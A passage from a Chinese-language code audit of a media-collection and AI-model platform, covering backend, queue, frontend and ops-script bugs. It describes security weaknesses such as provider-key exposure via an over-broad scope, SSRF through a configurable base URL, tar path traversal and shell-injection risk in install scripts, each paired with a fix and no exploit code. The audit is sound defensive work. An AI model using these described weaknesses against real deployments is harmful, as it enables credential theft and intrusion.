  - 证据：`app/services/import_service.py:62-67,93-95`；`app/api/imports.py:23-26`；`app/models.py:275-279`。
  - 修复：查重带 `deleted_at.is_(None)`；捕获 IntegrityError 回滚后重查；新建后补排 analyze/embed。
  - 置信度：CONFIRMED（deleted_at 遗漏）/ PLAUSIBLE（并发 500）。
- **[P3] 语义搜索、重排与批量导出都是逐条查库（N+1）**
  - 证据：`app/services/semantic_search.py:402-406,441-448`（重排对最多 120 条候选每条 2–3 次查询）；`app/api/assets.py:1174-1193`（导出每条 4 次查询）、`:1227-1266`（拆解导出每条约 7 次）。
  - 修复：按 id `in_()` 批量取素材/内容/转写建 dict。
  - 置信度：CONFIRMED。
- **[P3] 文件索引缓存到期后并发请求各自起一个全树遍历线程（雷群）；孤儿扫描同步整树 rglob 无上限；素材卡片每行两次 mkdir**
  - 证据：`app/core/storage.py:457-495,428-449,304-330`；`app/services/storage_lifecycle.py:322-353`；`app/api/assets.py:394,400,566-572`。
  - 修复：缓存加「刷新中」标记/单锁；`_cover_cache_dir()` 进程内只建一次；孤儿扫描后台化或复用文件索引缓存。
  - 置信度：CONFIRMED（行为）/ PLAUSIBLE（量级依赖并发）。
- **[P3] 向量与告警的「先查后插」没处理唯一键竞态，冲突会让整批一起失败**
  - 证据：`app/services/semantic_search.py:304-328`（`_upsert_embedding` select→add，批内 commit 无捕获）；`app/models.py:579`；`app/services/alerts.py:25-41`。
  - 修复：改数据库 upsert，或外层捕获 IntegrityError 后 rollback 重查更新。
  - 置信度：PLAUSIBLE。
- 次要观察：`app/services/understand_service.py:951-961` 先写 prefilter 漏斗又被 `routed` 整体覆盖；`semantic_search.py:402-405` 先 `recalled[:top_k]` 再过滤 deleted_at，软删素材占名额，返回可能少于 top_k；`app/services/storage_lifecycle.py:146-157` 删除素材时把队列里所有 queued 任务读进 Python 解析 asset_id（遗漏 `asset_ids` 列表/`content_id` 形状），队列长时删除接口变慢。
- 已核对未发现新问题：路径穿越/任意文件读（storage/媒体/头像/文章图片/SPA 回退）、文章 HTML 清洗与链接白名单、Range 解析、分页与排序边界、删除素材的磁盘清理与恢复、存储根切换、HMAC 媒体签名、CSRF、转码缓存键。

### D. 模型接入 / 模型探测 / 协议 / 理解与拆解 / 技能 / AI 接入

- **[P1] operate scope 窃取供应商密钥** — 见 P1 #1。
- **[P1] 供应商 base_url SSRF** — 见 P1 #2。
- **[P1] `temperature` 能力未传进运行调用** — 见 P1 #3。
- **[P2] `manual_override` 能力会被供应商连接改动打成 `stale`，与代码自身声明的语义相反**
  - 证据：`app/services/model_access_service.py:437-439`（注释「manual_override 不受版本影响」）、`:451`（trusted_sources 含 manual_override）、`:470`（仍要求 `same_revision and same_protocol and same_probe`）；触发 revision 变更的 `app/api/model_access.py:398-405,655-656`。
  - 场景：用户手填视频/图片能力后，改了一下供应商 base_url 或导入模型，手填能力立刻变不支持并显示「需重新检测」，槽位校验随之中断。
  - 修复：manual_override 不纳入 same_revision/same_probe 判定（仅协议变化时降级且保留设置）。
  - 置信度：CONFIRMED。
- **[P2] `reconcile_probes` 无视 `older_than_minutes`，把所有排队中的探测任务直接标成失败**
  - 证据：`app/api/model_access.py:940-952`（`if row.status == "queued" or not (... >= cutoff)`）；`:953-964` 批量标 error。
  - 场景：前端轮询超时后调 `POST /model-access/probes/reconcile {"older_than_minutes": 7}`，同一时刻刚排队的新探测也被标成「模型检测超时」，用户看到刚发起的检测立即报错。
  - 修复：删掉 `row.status == "queued" or`，只按 cutoff 判断（清理旧任务时按 `created_at < cutoff` 过滤）。
  - 置信度：CONFIRMED。
- **[P2] 认领（claim）没有锁：两个外部 agent 并发 claim 可能都拿到 200，或撞唯一约束返回 500**
  - 证据：`app/services/claim_lease.py:105-133`（`store.get` → `store.new`，无行锁/原子更新）；`app/models.py:796-798,825-827`（唯一约束）；`app/api/agent_breakdown.py:272-277`、`app/api/agent_understanding.py:351-360`（未捕获 IntegrityError）。
  - 修复：已有行用 `SELECT ... FOR UPDATE`/条件 UPDATE 抢占；未认领路径捕获 IntegrityError 回退为 ClaimConflict。
  - 置信度：PLAUSIBLE。
- **[P2] 拆解结果任一结构字段为非对象时，导出 Markdown 与导出接口 500**
  - 证据：`app/core/breakdown_contract.py:340-355`（`normalize_sections` 原样透传，不强制 dict）；`app/services/breakdown_doc.py:147-158,173-182,185-192,200-207`（直接 `.get`）；调用方 `app/api/assets.py:1254` 无 try/except，`POST /api/assets/export`（`:1166-1171`）批量走同一函数。
  - 修复：`normalize_sections` 对结构化字段做 `isinstance(..., dict)` 归一并保留原文；Markdown 渲染各段先判类型。
  - 置信度：CONFIRMED。
- **[P2] 外部回传理解结果不写类别/证据等级/置信度/用量等字段，拆解提示词被迫注入「置信度 0.00」**
  - 证据：`app/services/understanding_claim.py:172-179`（只写 summary/dimensions/timeline/status/error/produced_by/contract_version/model）；`app/models.py:707-732`（默认 `category="other"`、`understanding_confidence=0`、`evidence_class="words"`、`low_confidence=False`）；`app/services/breakdown_service.py:225-250`、`app/modules/breakdown.py:132-140`；`app/api/agent_understanding.py:313-327` 只改 `content.auto_category`。
  - 修复：落库时补齐这些字段（或契约强制外部填写、缺失置 None 而不是默认 0）。
  - 置信度：CONFIRMED。
- **[P3] 理解流程路由信息被整体覆盖，prefilter 漏斗统计丢失**
  - 证据：`app/services/understand_service.py:951-952` 写 prefilter，`:959-961` 用 `routed` 整体替换 `existing.routing`；对比 `app/services/breakdown_service.py:524-534` 先合并再补 prefilter。
  - 修复：先合并 routed 再补 prefilter。
  - 置信度：CONFIRMED。
- **[P3] 非标准上游响应体让 `parse_chat_response` 抛裸异常（探测归类 unknown）**
  - 证据：`app/modules/model_protocols.py:576-583`（`choices`/`message`/`tool_calls` 类型守卫不完整）、`:597,616`（text 为 None 时 `"".join` TypeError）；`app/services/model_probe.py:637-639,693`（`_parse_json_text` 结果直接 `.get`）。
  - 修复：各层做 `isinstance(..., dict/list)` 守卫，失败抛协议自身 `ProtocolError`。
  - 置信度：CONFIRMED（路径）/ PLAUSIBLE（取决于上游）。
- **[P3] 模型目录拉取失败无负缓存，探测期间每个模型都会重试一次 30 秒请求**
  - 证据：`app/services/model_catalog.py:245-271`（失败分支 `return _cache["index"]` 不更新时间戳）；`app/services/model_probe.py:206-234` 每次 `_chat` 都查目录（经 `effective_capability`）。
  - 修复：失败时记时间戳做短 TTL 负缓存，批量探测只调一次 `lookup_many`。
  - 置信度：CONFIRMED。
- **[P3] 请求体中的 `timeout` 字段被原样转发给上游**
  - 证据：`app/modules/model_protocols.py:225`（`body = dict(request)` 未剔除平台私有键）；调用方 `app/services/understand_service.py:739`、`app/modules/breakdown.py:261,301,378` 把 timeout 放进请求，`model_access_service.py:996` 又读它。
  - 修复：`chat_request` 开始先 `body.pop("timeout", None)`。
  - 置信度：PLAUSIBLE。
- 已核对未发现新问题：密钥脱敏/加密、调用日志脱敏、HMAC 媒体签名、槽位分配语义（除 manual_override 外）、技能与 AI 接入端点、模型输出不执行代码、前端 ModelAccess/AiAccess 的端点与请求体对齐。

### E. 队列 / worker / 调度 / 工作流 / 处理器

- **[P1] 回收判死的任务不关闭工作流步骤** — 见 P1 #5。
- **[P1] 视频理解在事件循环里同步跑 ffmpeg** — 见 P1 #6。
- **[P1] 文件名二次截断覆盖** — 见 P1 #7。
- **[P1] 外部拆解自动流程把步骤标成 DONE** — 见 P1 #8。
- **[P2] 收到停止信号立即 cancel（日志却说等任务结束）；转录线程不停、重启后任务还要卡 30 分钟才回收**
  - 证据：`app/workers/runner.py:416-420`（`await _stop.wait()` → 立刻 `t.cancel()`）；`app/modules/transcription.py:255` 是 `await asyncio.to_thread(...)`；`runner.py:294,214` 与 `app/core/queue.py:282-287` 回收阈值 30 分钟。
  - 场景：转录中 SIGTERM → `_run_one` 被 CancelledError 打断不走 `queue.fail`，job 仍 running；停容器要等线程自然跑完（无超时）或宽限期后 SIGKILL；新 worker 启动时心跳刚过期不满足 30 分钟条件，不回收 → 任务与素材状态挂 30 分钟。
  - 修复：停机先置 `_stop` 再限时等槽位收尾，不直接 cancel；`_startup_reconcile` 立即回收「本进程启动前就存在且无人持心跳」的 running 行。
  - 置信度：CONFIRMED。
- **[P2] B站 DASH 合并的 ffmpeg 没有超时、取消不杀进程，临时 `.m4s` 清理没有 try/finally**
  - 证据：`app/modules/media_download.py:429-435`（`proc.communicate()` 无 timeout、无 terminate/kill）；`:464-466,473-483`（只在正常路径 unlink，无 finally）；`:319`（`except Exception` 抓不到 CancelledError）。
  - 场景：ffmpeg 合并卡死 → 心跳照常刷，janitor 永不命中 → 永久占住 light 车道一个槽；取消时 ffmpeg 变孤儿继续写 target，稀疏 target 和两个 `.m4s` 留在素材目录。
  - 修复：`communicate(timeout=...)` 超时/取消时 `proc.kill()`；整个 `download_dash` 用 try/finally 清理临时文件和未完成 target。
  - 置信度：CONFIRMED。
- **[P2] Range 分片并行下载把整个分片读进内存，大视频峰值翻倍**
  - 证据：`app/modules/media_download.py:399-410`（`r.content` 整块 bytes 常驻）；默认 `parallel_above=20MB, concurrency=2`（`:297-298`）。
  - 场景：1.5GB 视频：两个约 750MB 分片并发，峰值 ≈ 视频全量，8GB NAS 上与 whisper/视频理解并发容易 OOM。
  - 修复：分片改用 `client.stream()` + `aiter_bytes` 边收边写，或限制单次 Range 大小。
  - 置信度：CONFIRMED。
- **[P2] 转录解码只读 stdout、stderr 事后才读且无超时，ffmpeg 报错多时管道死锁**
  - 证据：`app/modules/transcription.py:103-134`（只读 stdout，`finally` 里才 `stderr.read()`，`proc.wait()` 无 timeout；外层 `transcribe()` 255 无超时）。
  - 场景：损坏容器下 ffmpeg 逐包打错写满 stderr 管道缓冲（约 64KB）阻塞 → 本线程阻塞在 `stdout.read` → 互等死锁，心跳照常刷，janitor 不回收，heavy 槽永久占用。
  - 修复：`subprocess.run(..., timeout=...)`/`communicate` 或另起线程排空 stderr；整次解码加超时、超时 kill。
  - 置信度：PLAUSIBLE（无超时确认；死锁需足够多 stderr 输出）。
- **[P2] B站多P下载忽略单P失败，只返回第一P结果**
  - 证据：`app/workers/handlers.py:185-209`（循环内 `if result.ok` 才写 extras，`first_result` 直接作为整体结果；210-215 还有引用未定义 `policy` 的死代码）。
  - 场景：3P 视频 P1 成功、P2/P3 失败 → 返回 `ok=True`，素材库看起来正常实际少 2P；P1 失败、P2/P3 成功 → 整条 job 失败重试，三个 P 全部重下。
  - 修复：汇总每页失败信息，部分失败返回失败并跳过已成功页；删死代码。
  - 置信度：CONFIRMED。
- **[P2] 每次整页加载把 outbox 里最多 30 天历史全量回放，每个事件触发整页刷新；SSE 仍每连接每秒查库**
  - 证据：`web/src/layout/Layout.vue:70,81-93`（`lastEventId` 只在内存，刷新即丢）；`app/main.py:193-200`（无 Last-Event-ID 时 `after_id = 0`）；`app/core/events.py:48-54,74-88`（`where(id > after_id).limit(200)` 有数据就立刻继续，无间隔无上限）；`web/src/pages/Pipeline.vue:556-565,661-662`（每个事件触发 4 个 API）；`events.py:21-39`（`publish` 从不往 `_subscribers` 放，循环每秒查一次库）。
  - 场景：用了数周的库每次刷新/新标签接收数万条历史事件，Pipeline 页被反复要求重载，页面卡顿且把 API 打满。
  - 修复：前端把 lastEventId 存 localStorage 首连带上；服务端无 cursor 时只回放最近一小段并对历史回放节流；让 `publish` 真正唤醒订阅队列。
  - 置信度：CONFIRMED。
- **[P2] 并发注册工作流可能给同一素材建两条活动 run，步骤共享同一 dedup job 导致 job_id 撞车、步骤永久 QUEUED**
  - 证据：`app/services/workflow_engine.py:97-106`（`active_run` 查完才创建，PipelineRun 无活动 run 唯一约束，`models.py:407-428`）；`:411-412`（`enqueue` 相同 payload 返回同一 job）；`:562,583`（`start_step`/`complete_step` 按 `job_id` 取步骤，无排序无唯一，`models.py:436` 唯一约束只是 run_id+step）。
  - 场景：API 与 worker 进程（桌面版共用 SQLite）或两个 light 槽同时为素材 A 注册工作流：双方各建一条 run，两边步骤 `job_id` 都是同一 job J；worker 只标其中一条 → 另一条 run 步骤永远 QUEUED，下游永不释放。
  - 修复：活动 run 加数据库唯一约束（`(asset_id, kind)` 仅对活动状态生效）；`PipelineStep.job_id` 唯一或按 run_id 精确定位。
  - 置信度：PLAUSIBLE。
- **[P2] 重新下载失败会把素材的 `video_file`/`audio_file` 清空，旧的可用文件从记录里消失**
  - 证据：`app/workers/handlers.py:351-359`（先写 `asset.video_file = result.video_file` 再判 `result.ok`）；`app/modules/media_download.py:16-22`（`DownloadResult` 默认空串）；`app/api/assets.py:834-856`（重新下载入口不检查已有文件）。
  - 场景：已下载成功的素材点「重新下载」后新任务失败（CDN 412/超时）→ `video_file=""` 被 commit → 素材变成「下载失败」，旧文件仍在磁盘变孤儿，后续清理还可能删掉它。
  - 修复：只在 `result.ok` 时覆盖 video_file/audio_file，失败时保留旧值。
  - 置信度：CONFIRMED。
- 已核对未发现新问题：队列去重/部分唯一索引、SQLite 乐观锁 + PG SKIP LOCKED、调度器到期判定与单进程部署、DAG `_settle` 终止性、外部租约回收、预过滤 fail-open。
- 小问题未单列：`prefilter.py` 内重复定义（后定义覆盖前定义）；`Pipeline.vue` 的 `alertCount` 只取列表长度且上限 100、`TYPE_TEXT` 缺几个任务类型文案。

### F. 前端 UX / 前后端接线

- **[P1] 登录/首次设置回车提交两次** — 见 P1 #12。
- **[P2] 模型接入：提示条「检测模型」点开的是「接入模型供应商」弹窗，且预设成星算的「请去别处登录」**
  - 证据：`web/src/pages/ModelAccess.vue:145-153,1037,1042-1045`（`action === 'verify'` 调 `openAdd()`）、`:1414-1422`（openAdd 预设 xingsuan）、`:619-626`（xingsuan 预设没有导入按钮）；后端 `app/services/model_access_service.py:669-674`（两态都给 `action="verify"`）。
  - 场景：星算登录接入后页顶提示「模型可用，建议完成检测」→ 点「检测模型」弹出「接入模型供应商」弹窗，内容是星算登录重定向说明，没有模型可选；关掉后仍停原 tab，像功能坏了。
  - 修复：`action === 'verify'` 切到模型清单 tab 并滚动，或直接对 `unverified_work_types` 对应模型发起 probe。
  - 置信度：CONFIRMED。
- **[P2] 关键词采集：「仅入库」抓到的内容在界面上没有任何入口可看；`/crawl-tasks/contents`、`/crawl-tasks/search` 两条 REST 完全未接线**
  - 证据：`web/src/pages/Crawl.vue:16,47,52-54,133-150`（运行记录只显示 fetched/added 计数）、`:290-311`（`run()` 轮询 10 分钟到期静默退出无提示）；后端 `app/api/crawl_tasks.py:128-149,152-171`（试搜与按 task_id 查内容接口已就绪，为 CRAWL-04 而建）；`app/services/crawl_service.py:292`（仅 `to_candidate=true` 且视频才建 MediaAsset，素材库是内连接）。
  - 场景：关掉「进候选池」运行任务 → 运行记录看到「抓取 50 / 新增 50」→ 素材库一条也没有，页面上无处可看。
  - 修复：运行记录抽屉加「查看抓到内容」（调 `list_crawled_contents`）与任务卡「试搜」入口；`run()` 超时给「仍在后台执行」提示。
  - 置信度：CONFIRMED。
- **[P2] AI 接入：复制 Key 无条件提示「已复制」，HTTP 局域网地址下实际什么都没复制**
  - 证据：`web/src/pages/AiAccess.vue:686-689`（`navigator.clipboard?.writeText(...)` 不 await 不 catch，紧跟 `ElMessage.success('已复制')`）；对照同文件 `:798-811,813-832` 的 copyMcp/copyAgentPrompt 都 await + try/catch。
  - 场景：`http://<局域网IP>:9100`（非安全上下文 `navigator.clipboard` 为 undefined）新建 Key → 点「复制」→ 提示已复制但剪贴板为空；这个明文只显示这一次。
  - 修复：改为 async + try/catch，失败提示手动复制；未复制时关弹窗二次确认。
  - 置信度：CONFIRMED。
- **[P2] AI 接入：新建 Key 的「创建」按钮无防重，双击会建出两把 Key 且丢掉其中一把明文**
  - 证据：`web/src/pages/AiAccess.vue:405`（按钮无 `:loading`/`:disabled`）、`:675-684`（`create()` 无 busy 守卫）；后端 `app/api/ai_access.py:51-68`（每次 POST 生成独立密钥，明文只返回一次）。
  - 修复：`creating` 状态同时用于按钮 loading 和入口守卫。
  - 置信度：CONFIRMED。
- **[P2] 模型接入：星算验证码输入框按回车会并发两次登录，同一条一次性验证码被提交两遍**
  - 证据：`web/src/pages/ModelAccess.vue:77`（form submit）、`:105`（`@keyup.enter="loginXingsuan"`）、`:1455-1512`（无 `if (xsLoggingIn.value) return`，`:1462` 才置 true）、`:1475`（注释明确验证码一次性）；`app/api/model_access.py:691-725`、`app/modules/xingsuan_account.py:150-205`。
  - 修复：函数开头加 `if (xsLoggingIn.value) return`，验证码输入框加 `:disabled="xsLoggingIn"`。
  - 置信度：CONFIRMED（前端双请求确定；后端结果 PLAUSIBLE）。
- **[P2] 处理队列：每 5 秒轮询把整块面板置为 loading（遮罩/转圈闪烁），后端出错时每 5 秒弹一次错误 toast**
  - 证据：`web/src/pages/Pipeline.vue:163`（`v-loading="loading"`）、`:556-588`（`load()` 开头置 true，只有 try/finally 没有 catch）、`:660`（`setInterval(load, 5000)`）；`web/src/api.ts:164-184`（拦截器对任意失败请求 `ElMessage.error`）。
  - 修复：轮询改 `load({ silent: true })`（不置 loading）并 catch 静默/退避；loading 只用于首次和手动刷新。
  - 置信度：CONFIRMED。
- **[P2] AI 接入 → 调用日志：只取最近 100 条且无分页，「共 N 条」把当前页长度当总数，筛选/Key 下拉也只覆盖这 100 条**
  - 证据：`web/src/pages/AiAccess.vue:615-622`（不带 limit/offset）、`:297`（`共 {{ filteredLogs.length }} 条`）、`:624-637`；后端 `app/api/ai_access.py:81-86`（limit 默认 100 上限 500，已有 offset）。
  - 修复：把 status/key_id/limit/offset 下推给后端并复用 `PagedBar`；无总数头时文案改「最近 N 条」。
  - 置信度：CONFIRMED。
- **[P3] SSE 实时刷新事件 `xsai:events-changed` 只有未缓存的 Pipeline 监听，被 keep-alive 的总览/素材库无人监听**
  - 证据：`web/src/layout/Layout.vue:76-109`（派发 `xsai:events-changed`）；唯一监听者 `web/src/pages/Pipeline.vue:662`（Pipeline 未设 keepAlive）；`web/src/router.ts:30,37`（只有 overview、assets 设 keepAlive）；`Overview.vue:297,612-615`（无事件监听）、`Assets.vue:1729-1746`（onActivated 不重拉）。
  - 修复：在 Overview 等 keep-alive 页注册 `xsai:events-changed` 监听，用 silent load 刷新并在卸载/失活时移除。
  - 置信度：CONFIRMED。
- **[P3] 采集 / 关注列表的长轮询不随页面卸载取消（FollowedCreators 计时器在请求挂起时永不清理）**
  - 证据：`web/src/pages/Crawl.vue:290-311`（10 分钟 while + setTimeout 循环，无 onUnmounted）；`web/src/pages/FollowedCreators.vue:842-868,999-1016`（interval 只在 finally 清理）；`web/src/api.ts:23`（axios 未设 timeout，默认永不超时）。
  - 修复：加 onUnmounted 清理并置 alive 标志或 AbortController；api.ts 设合理超时。
  - 置信度：CONFIRMED。
- **[P3] 模型接入：选「指定模型」但未挑模型就点保存，界面提示「已保存模型分配」，实际被后端记成「留空（不运行）」**
  - 证据：`web/src/pages/ModelAccess.vue:944-958,375,1814-1819`；后端 `app/api/model_access.py:1263-1265`（`left_empty = primary is None and fallback is None`，不接收前端意图）、`:1286-1287`（recommend 跳过 left_empty）；`app/services/model_access_service.py:843`。
  - 修复：AssignmentBody 增加显式 `left_empty`，或前端在 emptyChoice=false 且两模型皆空时禁止保存并提示；toast 以后端为准。
  - 置信度：CONFIRMED。
- **[P3] 生产构建仍包含 `/design-preview` 样张页，且路由守卫无条件放行未登录访问**
  - 证据：`web/src/router.ts:21-23`（注释「确定后移除」）、`:47-51`（守卫第一行放行）；`web/src/pages/DesignPreview.vue` 纯静态假数据。
  - 修复：路由改为 DEV 条件注册或删除；守卫不要给它开白名单。
  - 置信度：CONFIRMED。
- **[P3] 素材库转录不可用弹窗用 `dangerouslyUseHTMLString` 直接插后端文案，未转义**
  - 证据：`web/src/pages/Assets.vue:1602-1632`（headline/technical 拼进 html，`:1627` `dangerouslyUseHTMLString: true`）；`app/core/runtime_capabilities.py:27,111`（当前是静态中文文案）。
  - 修复：改用文本模式弹窗（去掉 dangerouslyUseHTMLString），富文本用 SafeHtml 组件。
  - 置信度：PLAUSIBLE（当前注入源静态，风险低）。
- **[P3] 账号中心：手动粘 Cookie 表单里所有字段都标成「凭证」，B 站 5 个输入框无法区分**
  - 证据：`web/src/pages/Accounts.vue:202-205`（`:label="f.required ? '* ' + '凭证' : '凭证'"`，真实字段名只在 placeholder）；`app/modules/bilibili.py:152-158`（5 字段）、`app/modules/douyin.py:603-607`（3 字段）。
  - 修复：label 改为 `(f.required ? '* ' : '') + f.label` 并去掉 60px 硬编码宽度。
  - 置信度：CONFIRMED。
- **[P3] 关键词采集：运行记录抽屉的状态列直接渲染英文枚举值**
  - 证据：`web/src/pages/Crawl.vue:136-140`（`{{ row.status }}`）；对照 `web/src/pages/FollowedCreators.vue:783-785` 已有 `runStatusText` 中文映射。
  - 修复：复用中文映射，未知值原样回显。
  - 置信度：CONFIRMED。
- 已核对未发现新问题：全部页面与 `api.generated.ts` 的 operationId 对齐（122 使用 / 0 悬空）、`SafeHtml`/`safeUrl` 无 XSS/open redirect、Layout 登出与 cookie 兜底、账号扫码 `activeSessionId` 防串台、Pager 语义搜索分页隐藏、设置页各 PUT 形状。

### G. 运维 / 升级 / 桌面端 / 部署脚本

- **[P1] CLI Docker 升级先 pin 后健康检查** — 见 P1 #13。
- **[P1] local 升级停不掉 systemd/launchd 常驻服务** — 见 P1 #14。
- **[P1] `.env.example` `PLATFORM_SERVE_FRONTEND=false`** — 见 P1 #15。
- **[P1] `backup-local.sh` 热拷贝 WAL SQLite** — 见 P1 #16。
- **[P1] `MODE=local` 升级停服后失败无人重启** — 见 P1 #17。
- **[P2] 边车回滚在停服后才校验/恢复备份，校验失败（备份缺文件、损坏、为空）也会把 API/worker 留成停止状态**
  - 证据：`app/updater/engine.py:307,313,329,332-336`（`_restore` 失败置 failed 直接 return，跳过 `:355-357` 的 `_rollback`）；`app/updater/service.py:538-587,618-620`（备份校验失败发生在动数据库之前）。
  - 修复：把备份归档结构校验提前到停服之前；确认 DB 未被动过的校验失败照常 `_rollback(target)` 恢复旧服务。
  - 置信度：CONFIRMED。
- **[P2] `restore-local.sh` 的 EXIT trap 会在最后一步替换失败时删掉刚挪走的唯一原数据目录**
  - 证据：`scripts/restore-local.sh:37-45`（`cleanup` 有 `rm -rf "$SAFETY"`）、`:97-109`（`SAFETY="$OLD"` → `mv "$DATA_DIR" "$OLD"` → `mv "$STAGE" "$DATA_DIR"` → `rm -rf "$OLD"` → `SAFETY=""`）。
  - 场景：107 行因磁盘满/权限/中断失败 → `set -e` 退出触发 trap → `rm -rf` 删掉唯一原始数据目录（含 secret.key、素材）；注释说「Keep the live database recoverable」与实际相反。
  - 修复：`cleanup` 不删 `$OLD`；替换失败时把 `$OLD` 移回 `$DATA_DIR`，成功后才删旧目录。
  - 置信度：CONFIRMED（代码路径）。
- **[P2] CLI 升级（Docker 与 local）健康检查只看 HTTP 200，不校验 `app_version == TARGET` 与 `db_in_sync`**
  - 证据：`scripts/upgrade.sh:147-154`（`curl -fsS .../version >/dev/null` 即 exit 0）、`:103-110`（local 同样）；OPS-01 的 `health_is_target` 只落在边车引擎。
  - 修复：解析响应断言版本与 `db_in_sync is True`。
  - 置信度：PLAUSIBLE。
- **[P2] `upgrade.sh` 计算边车镜像引用时 `docker compose config` 缺 `--profile updater`，`--pin-updater` 永不生效、每次误报「无配套边车镜像」**
  - 证据：`scripts/upgrade.sh:129-137`（`docker compose config --format json` 不带 profile）；`docker-compose.yml:179`（platform-updater 属 `profiles: ["updater"]`）；对照 `app/updater/service.py:332-336` 已显式加 `--profile updater`。已实测不加 profile 只输出 db/platform-api/platform-worker。
  - 修复：127-131 行加 `--profile updater`。
  - 置信度：CONFIRMED。
- **[P2] `.env.local-install` 里 `PLATFORM_DATABASE_URL` 无引号写入，随后被 shell 当源码 source；含 `$`/反引号/空格/`#` 的密码会被展开、截断或执行，且文件默认不设 600 权限**
  - 证据：`scripts/install-local.sh:164-174`（未加引号的 heredoc；只有 112 行对 secret.key chmod 600）；`scripts/lib/local-install.sh:44-52`（`set -a; . "$file"; set +a`）、`:110-117`、`scripts/backup-local.sh:13-18`；`install-local.sh:255,280`（systemd `Environment=PLATFORM_DATABASE_URL=$DB_URL` 无引号，`%` 会被当 specifier）。
  - 修复：写入时做 shell 安全转义并 chmod 600；systemd `Environment=` 加引号并把 `%` 写成 `%%`。
  - 置信度：CONFIRMED。
- **[P2] `restore.sh` 与 `restore-local.sh` 解压用户提供的备份包/嵌套 tar 时不做成员路径校验，可写到目标目录之外**
  - 证据：`scripts/restore.sh:30`、`scripts/restore-local.sh:46,102`（`tar xzf` 只查存在性，不看成员名）；对照 `app/updater/service.py:456-475` 的 `_unsafe_archive_member` 有专门防线；`restore.sh:24-26` 在 `.sha256` 缺失时静默跳过完整性校验。
  - 修复：解压前遍历成员复用同款校验；`.sha256` 缺失即拒绝。
  - 置信度：CONFIRMED。
- **[P2] 四个备份/恢复脚本硬编码 `sha256sum`，macOS 默认没有该命令，文档承诺的 macOS 无 Docker 路径直接失败**
  - 证据：`scripts/backup-local.sh:68`、`scripts/restore-local.sh:33`、`scripts/backup.sh:82`、`scripts/restore.sh:25`，无 `shasum` 回退；`README.md:168-176` 的 macOS 前置只要求 uv 与 ffmpeg。
  - 修复：封装 `hash_file()` 兼容 `sha256sum` 与 `shasum -a 256`。
  - 置信度：CONFIRMED。
- 已核对未发现新问题：桌面端启动脚本、Dockerfile（除缺转录运行库的既有 OBS-05）、nginx demo 配置、release workflow 结构。

---

## 三、建议的处理顺序

1. **安全先做（P1 1–2 + 安全 P2 CGNAT + P3 几项）**：`operate` scope 越权、`base_url` SSRF、CGNAT、MCP 端口/scope。
2. **会让用户看到坏结果/卡死的（P1 3–11）**：temperature、语义维度、队列回收不关步骤、worker 阻塞 ffmpeg、文件覆盖、外部拆解步骤误标、重扫身份冲突、同步并发、平台状态码被吞。
3. **前端假成功/点不动（P1 12 + 前端 P2）**：登录双提交、检测模型弹错窗、复制 Key、双建 Key、仅入库内容看不到、轮询闪烁。
4. **升级/备份会弄挂或丢数据（P1 13–17 + 运维 P2）**：pin 顺序、local 停服、env.example、WAL 热拷贝、失败自动拉起、回滚顺序、trap 删数据、tar 路径。
5. 其余 P2/P3 按模块排期。

> 本报告只做审查，未改动代码、未发版、未升级 NAS。
